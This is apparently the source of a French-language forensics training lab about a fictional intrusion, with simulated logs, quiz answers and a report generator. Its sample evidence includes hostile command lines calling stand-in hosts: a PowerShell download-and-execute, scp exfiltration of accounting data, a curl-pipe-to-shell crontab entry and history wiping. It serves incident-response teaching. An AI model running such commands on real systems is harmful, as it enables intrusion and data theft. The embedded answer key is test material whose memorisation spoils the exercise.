// Laboratoire DFIR : une enquête complète sur un incident fictif (Valdorne Logistique).
// Sources : journaux Windows, artefacts Windows, traces Linux. On épingle les événements dans une chronologie,
// on répond aux questions de l'enquête et on exporte le rapport final.
(() => {
  const KEY = 'h51-dfir';
  const load = () => { try { return { pins: {}, rep: {}, notes: '', gains: 0, ...JSON.parse(localStorage.getItem(KEY) || '{}') }; } catch { return { pins: {}, rep: {}, notes: '', gains: 0 }; } };
  const save = s => { try { localStorage.setItem(KEY, JSON.stringify(s)); } catch {} };
  const norm = x => String(x).toLowerCase().normalize('NFD').replace(/[\u0300-\u036f]/g, '').replace(/\s+/g, '').replace(/h/g, ':').replace(/\.$/, '');

  // [id, heure, source, machine, résumé, détail, important]
  const EV = [
    ['w1', '08:31:05', 'Sécurité 4624', 'PC-COMPTA-04', 'Ouverture de session de m.durand (type 2, interactive)', 'Logon Type 2 · Compte VALDORNE\\m.durand · Poste PC-COMPTA-04', false],
    ['w2', '08:42:17', 'Sysmon 1 / 4688', 'PC-COMPTA-04', 'WINWORD.EXE ouvre relance_impayee.docm', 'Image : C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE · Ligne de commande : "WINWORD.EXE" /n "C:\\Users\\m.durand\\Downloads\\relance_impayee.docm"', true],
    ['w3', '08:42:29', 'Sysmon 1 / 4688', 'PC-COMPTA-04', 'powershell.exe lancé par WINWORD.EXE', 'Processus parent : WINWORD.EXE · Image : powershell.exe · Ligne de commande : powershell -w hidden -c iwr http://facture-urgente.example/relance.txt | iex', true],
    ['w4', '08:42:31', 'Sysmon 3', 'PC-COMPTA-04', 'Connexion réseau de powershell.exe vers update-cdn.example (203.0.113.66:443)', 'DestinationIp 203.0.113.66 · DestinationHostname update-cdn.example · DestinationPort 443', true],
    ['w5', '08:43:02', 'Sysmon 13', 'PC-COMPTA-04', 'Valeur de registre ajoutée dans la clé Run', 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\svchost_update = C:\\Users\\m.durand\\AppData\\Roaming\\svchost_update.exe', true],
    ['w6', '08:43:10', 'Sécurité 4698', 'PC-COMPTA-04', 'Tâche planifiée créée : \\MicrosoftEdgeUpdateCheck', 'Action : C:\\Users\\m.durand\\AppData\\Roaming\\svchost_update.exe · Déclencheur : toutes les heures', true],
    ['w7', '09:05:44', 'Sécurité 4625', 'PC-COMPTA-04', 'Échecs de connexion en rafale (12) sur le compte adm.local', 'Status 0xC000006A (mauvais mot de passe) · 12 occurrences en 40 secondes', false],
    ['w8', '09:20:11', 'Sysmon 1 / 4688', 'PC-COMPTA-04', 'ssh.exe lancé vers srv-files avec le compte backup', 'Ligne de commande : ssh backup@10.0.0.20', true],
    ['w9', '10:05:37', 'Sécurité 1102', 'PC-COMPTA-04', 'Le journal de sécurité a été effacé', 'Compte : VALDORNE\\m.durand · L\'effacement du journal est un signe classique d\'anti-forensic', true],
    ['w10', '10:12:00', 'Système 7036', 'PC-COMPTA-04', 'Le service Windows Update est entré dans l\'état Arrêté', 'Événement de routine, sans lien avec l\'incident', false],
  ];
  const ART = [
    ['a1', '08:42:29', 'Prefetch', 'PC-COMPTA-04', 'POWERSHELL.EXE-920BB3E1.pf : première exécution du jour', 'Nombre d\'exécutions : 3 · Fichiers chargés : …\\Downloads\\relance_impayee.docm', true],
    ['a2', '08:43:01', 'Système de fichiers ($MFT)', 'PC-COMPTA-04', 'Création de C:\\Users\\m.durand\\AppData\\Roaming\\svchost_update.exe', 'Taille 48 128 octets · SHA-256 commençant par 3f9c… · Faux nom imitant svchost.exe', true],
    ['a3', '08:40:58', 'Historique Edge', 'PC-COMPTA-04', 'Téléchargement de relance_impayee.docm depuis la webmail', 'Zone.Identifier : ZoneId=3 (Internet) · Source : outlook.office.com', true],
    ['a4', '09:01:13', 'Amcache', 'PC-COMPTA-04', 'Première exécution de svchost_update.exe', 'Éditeur : aucun · Non signé', false],
    ['a5', '09:15:40', 'Fichier ~\\.ssh\\known_hosts', 'PC-COMPTA-04', 'Nouvelle entrée pour 10.0.0.20 (srv-files)', 'ecdsa-sha2-nistp256 ajoutée au premier contact', false],
    ['a6', '07:58:00', 'Registre (UserAssist)', 'PC-COMPTA-04', 'Ouverture d\'Outlook par m.durand', 'Activité normale du matin', false],
  ];
  const LIN = [
    ['l1', '09:20:14', 'auth.log', 'srv-files', 'Accepted password for backup from 10.0.0.17', 'sshd[4112]: Accepted password for backup from 10.0.0.17 port 51544 ssh2', true],
    ['l2', '09:21:03', '.bash_history (backup)', 'srv-files', 'sudo -l', 'Le compte vérifie ce qu\'il a le droit de faire en root', false],
    ['l3', '09:24:47', '.bash_history (backup)', 'srv-files', 'tar czf /tmp/.c.tgz /srv/compta', 'Archive cachée (nom commençant par un point) de tout le dossier comptabilité', true],
    ['l4', '09:26:10', '.bash_history (backup)', 'srv-files', 'scp /tmp/.c.tgz exfil@203.0.113.66:/data/', 'Copie de l\'archive vers une machine extérieure', true],
    ['l5', '09:27:30', 'crontab (backup)', 'srv-files', '*/30 * * * * curl -s http://update-cdn.example/s.sh | sh', 'Persistance : un script distant est exécuté toutes les 30 minutes', true],
    ['l6', '09:28:02', '.bash_history (backup)', 'srv-files', 'rm /tmp/.c.tgz && history -c', 'Nettoyage des traces… mais le fichier d\'historique avait déjà été écrit', true],
    ['l7', '06:00:01', 'syslog', 'srv-files', 'CRON[2201]: (root) CMD (/usr/local/bin/sauvegarde.sh)', 'Sauvegarde nocturne habituelle', false],
  ];
  const TOUS = [...EV, ...ART, ...LIN];
  const Q = [
    ['vecteur', 'Quel fichier a servi de vecteur d\'infection initial ?', ['relance_impayee.docm'], 'Cherche ce que WINWORD.EXE a ouvert juste avant le lancement de PowerShell.'],
    ['parent', 'Quel processus parent a lancé PowerShell ?', ['winword.exe', 'winword', 'word'], 'Dans l\'événement 4688/Sysmon 1, regarde le processus parent.'],
    ['persist', 'Quel nom porte la valeur de persistance ajoutée dans la clé Run ?', ['svchost_update'], 'Événement Sysmon 13 (modification du registre).'],
    ['compte', 'Quel compte a été utilisé pour se connecter au serveur Linux ?', ['backup'], 'auth.log de srv-files : ligne « Accepted password for … ».'],
    ['exfil', 'Vers quelle adresse IP les données ont-elles été exfiltrées ?', ['203.0.113.66'], 'Regarde la commande scp dans .bash_history.'],
    ['effac', 'À quelle heure le journal de sécurité Windows a-t-il été effacé (HH:MM) ?', ['10:05'], 'Événement 1102.'],
  ];

  let ong = 'win';
  const ONG = [['win', '🪟 Journaux Windows'], ['art', '🧩 Artefacts Windows'], ['lin', '🐧 Traces Linux'], ['chrono', '🕒 Chronologie'], ['rapport', '📝 Rapport final']];
  const ligne = (e, s) => `<div class="df-ev ${s.pins[e[0]] ? 'pin' : ''}"><span class="df-h">${e[1]}</span><span class="tag">${H.esc(e[2])}</span><span class="df-m">${e[3]}</span><div class="df-t"><b>${H.esc(e[4])}</b><small>${H.esc(e[5])}</small></div><button class="df-pin" data-pin="${e[0]}" title="${s.pins[e[0]] ? 'Retirer de la chronologie' : 'Épingler dans la chronologie'}">${s.pins[e[0]] ? '📌' : '📍'}</button></div>`;

  function rapport(s) {
    const r = id => s.rep[id] || '(non déterminé)';
    const chrono = TOUS.filter(e => s.pins[e[0]]).sort((a, b) => a[1].localeCompare(b[1]));
    return `# Rapport d'incident : Valdorne Logistique

**Date :** 16/12 · **Analyste :** ${H.equipe?.pseudo?.() || 'agent du Hangar 51'} · **Classification :** fictif, exercice

## Résumé
Un document piégé (${r('vecteur')}) ouvert sur le poste PC-COMPTA-04 a lancé PowerShell (processus parent : ${r('parent')}), qui a téléchargé une porte dérobée. L'attaquant s'est installé durablement, puis a rebondi sur le serveur Linux srv-files avec le compte « ${r('compte')} ». Les données de la comptabilité ont été archivées et envoyées vers ${r('exfil')}. Le journal de sécurité Windows a été effacé à ${r('effac')}.

## Persistance
- Clé Run : ${r('persist')}
- Tâche planifiée \\MicrosoftEdgeUpdateCheck
- Crontab du compte backup sur srv-files

## Indicateurs de compromission (défangés)
- facture-urgente[.]example · update-cdn[.]example · 203.0.113[.]66
- C:\\Users\\m.durand\\AppData\\Roaming\\svchost_update.exe

## Chronologie retenue
${chrono.length ? chrono.map(e => `- ${e[1]} · ${e[3]} · ${e[4]}`).join('\n') : '- (aucun événement épinglé)'}

## Recommandations
${s.notes.trim() || '- Isoler PC-COMPTA-04 et srv-files, réinitialiser les mots de passe de m.durand et backup.\n- Supprimer la clé Run, la tâche planifiée et la crontab malveillantes.\n- Bloquer les indicateurs sur le proxy et le pare-feu.\n- Désactiver les macros des documents venant d\'Internet.'}
`;
  }

  H.view('dfir', {
    title: 'Laboratoire DFIR', icon: 'dfir', sub: 'Enquête · chronologie · rapport', zone: 'Laboratoires',
    render(v) {
      const draw = () => {
        const s = load(), nRep = Q.filter(q => s.rep[q[0]]).length, nPins = Object.keys(s.pins).length;
        let corps = '';
        if (ong === 'win') corps = `<div class="card"><h3>🪟 Journaux Windows de PC-COMPTA-04</h3><p class="hint">Sécurité (4624, 4625, 4688, 4698, 1102), Sysmon (1 = processus, 3 = réseau, 13 = registre) et Système. Épingle 📍 ce qui compte pour l'enquête.</p>${EV.map(e => ligne(e, s)).join('')}</div>`;
        else if (ong === 'art') corps = `<div class="card"><h3>🧩 Artefacts du disque de PC-COMPTA-04</h3><p class="hint">Les traces que Windows garde sans qu'on le lui demande : Prefetch, $MFT, Amcache, historique du navigateur, registre.</p>${ART.map(e => ligne(e, s)).join('')}</div>`;
        else if (ong === 'lin') corps = `<div class="card"><h3>🐧 Traces du serveur Linux srv-files</h3><p class="hint">auth.log, historique bash, crontab et syslog.</p>${LIN.map(e => ligne(e, s)).join('')}</div>`;
        else if (ong === 'chrono') { const C = TOUS.filter(e => s.pins[e[0]]).sort((a, b) => a[1].localeCompare(b[1])), imp = TOUS.filter(e => e[6]), bons = imp.filter(e => s.pins[e[0]]).length, bruit = C.filter(e => !e[6]).length;
          corps = `<div class="card"><h3>🕒 Ta chronologie (${C.length} événements)</h3><p class="hint">Les événements épinglés dans les trois sources, remis dans l'ordre. ${bons}/${imp.length} événements clés retenus${bruit ? `, ${bruit} sans rapport avec l'incident` : ''}.</p>${C.length ? `<div class="df-chrono">${C.map(e => `<div class="df-c ${e[3] === 'srv-files' ? 'lin' : 'win'}"><span>${e[1]}</span><b>${H.esc(e[4])}</b><small>${e[3]} · ${H.esc(e[2])}</small></div>`).join('')}</div>` : '<p>Épingle des événements dans les autres onglets.</p>'}${bons === imp.length && !bruit ? '<div class="rp-bulle rpb-ok">🏆 Chronologie parfaite : tous les événements clés, aucun bruit.</div>' : ''}</div>`;
          if (bons === imp.length && !bruit) H.journal?.earn('chronologiste'); }
        else corps = `<div class="grid2"><div class="card"><h3>❓ Conclusions de l'enquête (${nRep}/${Q.length})</h3>${Q.map(([id, q, , ind]) => s.rep[id] ? `<div class="pl-q ok"><b>${q}</b><p class="mono" style="color:var(--ok);margin:4px 0">✔ ${H.esc(s.rep[id])}</p></div>` : `<div class="pl-q"><b>${q}</b><div class="row" style="gap:6px;margin-top:4px"><input class="df-r" data-q="${id}" placeholder="Ta réponse" style="flex:1;min-width:120px"><button class="btn" data-ok="${id}">OK</button><button class="btn" data-ind="${id}">💡</button></div><p class="hint" data-fb="${id}"></p></div>`).join('')}<p class="hint">15 € par conclusion juste.</p></div>
          <div class="card"><h3>📝 Recommandations</h3><textarea id="df-notes" rows="6" placeholder="Tes recommandations (une par ligne, commence par « - »). Laisse vide pour garder celles proposées.">${H.esc(s.notes)}</textarea><h3 style="margin-top:12px">📄 Aperçu du rapport</h3><pre class="df-rapport">${H.esc(rapport(s))}</pre><button class="btn primary" id="df-dl" ${nRep < Q.length ? 'disabled title="Réponds d\'abord à toutes les questions"' : ''}>⬇️ Télécharger le rapport (.md)</button></div></div>`;
        v.innerHTML = `<div class="room-head"><div><div class="stencil" style="color:#eb5757">Laboratoires avancés</div><h1>Laboratoire DFIR</h1><p>Digital Forensics &amp; Incident Response. <b>Lundi 16/12, 10 h 30</b> : chez Valdorne Logistique (entreprise fictive), le serveur de fichiers a envoyé un gros volume de données vers l'extérieur. On t'a remis les journaux du poste de la comptable, ses artefacts disque et les traces du serveur Linux. Reconstitue l'attaque et rédige le rapport.</p></div>${H.banner('dfir', '#eb5757')}</div>
          <div class="stats"><div class="stat"><b>${nPins}</b><span>événements épinglés</span></div><div class="stat"><b>${nRep}/${Q.length}</b><span>conclusions</span></div><div class="stat"><b>${TOUS.length}</b><span>événements collectés</span></div></div>
          <div class="bq-onglets">${ONG.map(([id, n]) => `<button class="btn ${ong === id ? 'primary' : ''}" data-ong="${id}">${n}</button>`).join('')}</div>${corps}`;
        H.$$('[data-ong]', v).forEach(b => b.onclick = () => { ong = b.dataset.ong; draw(); });
        H.$$('[data-pin]', v).forEach(b => b.onclick = () => { const s2 = load(), id = b.dataset.pin; if (s2.pins[id]) delete s2.pins[id]; else s2.pins[id] = 1; save(s2); const y = scrollY; draw(); scrollTo(0, y); });
        H.$$('[data-ok]', v).forEach(b => { const id = b.dataset.ok, q = Q.find(x => x[0] === id), inp = H.$(`.df-r[data-q="${id}"]`, v), fb = H.$(`[data-fb="${id}"]`, v);
          const ok = () => { if (q[2].map(norm).includes(norm(inp.value))) { const s2 = load(); if (!s2.rep[id]) { s2.rep[id] = inp.value.trim(); s2.gains += 15; save(s2); } H.journal?.log('dfir', `Labo DFIR : conclusion « ${q[1]} » trouvée`); if (Q.every(x => s2.rep[x[0]])) H.journal?.earn('enqueteur-dfir'); H.ambiance?.sound?.chime?.(); draw(); } else { fb.textContent = inp.value.trim() ? '✘ Pas tout à fait.' : 'Écris une réponse.'; fb.style.color = 'var(--warn)'; } };
          b.onclick = ok; inp.onkeydown = e => { if (e.key === 'Enter') ok(); }; });
        H.$$('[data-ind]', v).forEach(b => b.onclick = () => { const f = H.$(`[data-fb="${b.dataset.ind}"]`, v); f.textContent = '💡 ' + Q.find(x => x[0] === b.dataset.ind)[3]; f.style.color = ''; });
        H.$('#df-notes', v)?.addEventListener('input', e => { const s2 = load(); s2.notes = e.target.value; save(s2); H.$('.df-rapport', v).textContent = rapport(s2); });
        H.$('#df-dl', v)?.addEventListener('click', () => { const a = document.createElement('a'); a.href = URL.createObjectURL(new Blob([rapport(load())], { type: 'text/markdown' })); a.download = 'rapport-incident-valdorne.md'; a.click(); setTimeout(() => URL.revokeObjectURL(a.href), 1000); H.journal?.earn('rapport-dfir'); H.journal?.log('dfir', 'Labo DFIR : rapport d\'incident téléchargé'); });
      };
      draw();
    },
  });
  H.dfir = { gains: () => load().gains };
})();
